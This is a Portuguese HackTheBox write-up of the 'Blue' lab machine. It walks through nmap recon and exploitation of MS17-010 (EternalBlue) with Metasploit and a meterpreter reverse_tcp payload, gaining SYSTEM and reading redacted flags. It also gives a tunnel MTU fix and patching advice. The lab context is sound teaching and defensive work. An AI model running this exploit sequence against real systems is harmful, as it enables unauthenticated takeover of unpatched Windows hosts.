# HackTheBox — Blue

**Dificuldade:** Easy · **OS:** Windows · **Categoria:** smb · metasploit · MS17-010 (EternalBlue)

A contraparte Windows da Lame: um **RCE no kernel** via SMBv1, pega **SYSTEM** direto.
Resolvida 100% por CLI (sem GUI/VNC), dirigindo uma VM Kali.

## Recon

```
$ nmap -sT -Pn -p139,445 <target>
PORT    STATE SERVICE
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```

SMB (139/445) aberto. O alvo é **Windows 7 Professional 7601 SP1 x64** — candidato ao MS17-010.

## A vulnerabilidade — MS17-010 "EternalBlue" (CVE-2017-0144)

Corrupção de memória no **SMBv1**: um erro no tratamento de pacotes `Trans2` permite
escrever além do buffer no **pool não-paginado do kernel**. Com um *grooming* de heap dá
pra sobrescrever estruturas e executar shellcode em **ring 0** — controle total da máquina,
**sem autenticação**. Foi o exploit vazado da NSA que alimentou o WannaCry (2017).

## Exploração

```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS <target>
msf6 > set LHOST <vpn-ip>
msf6 > set payload windows/x64/meterpreter/reverse_tcp
msf6 > exploit
[+] ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] Meterpreter session 1 opened
[+] =-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=
```

Resource file em [`blue.rc`](blue.rc).

Shell como **`NT AUTHORITY\SYSTEM`** → as duas flags na mesma sessão:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > cat C:/Users/haris/Desktop/user.txt
********************************   (32 hex — redigida)
meterpreter > cat C:/Users/Administrator/Desktop/root.txt
********************************   (32 hex — redigida)
```

### Gotcha real: EternalBlue travando na VPN (MTU)

O exploit **emperrava** em `Sending all but last fragment of exploit packet` e nunca abria
sessão — sempre no mesmo ponto. Não era o exploit: o EternalBlue manda um **pacote enorme**,
e sobre o túnel OpenVPN ele precisava fragmentar; a fragmentação furava no caminho (os
pacotes pequenos — nmap, handshake SMB — passavam; só o gigante do exploit emperrava).

Fix: **baixar a MTU do túnel e clampar o MSS** pra os segmentos caberem:

```
ip link set dev tun0 mtu 1300
iptables -t mangle -A OUTPUT -p tcp --tcp-flags SYN,RST SYN \
  -d <lab-subnet> -j TCPMSS --set-mss 1200
```

Depois disso passou de primeira. **Lição: nem todo "exploit failed" é o exploit — às vezes
é a rede no meio.**

## Correção (defesa)

- **Patch MS17-010** (março/2017). Nunca rodar Windows sem os updates críticos.
- **Desabilitar SMBv1** — é legado e cheio de buracos; usar SMBv2/3.
- **Segmentar a rede** e bloquear a 445 na borda; SMB jamais exposto à internet.
- IDS/IPS pega a assinatura do EternalBlue facilmente — monitorar.

Mesma moral da Lame, do lado Windows: **software desatualizado = RCE de graça**. Patch
management é a defesa nº 1.
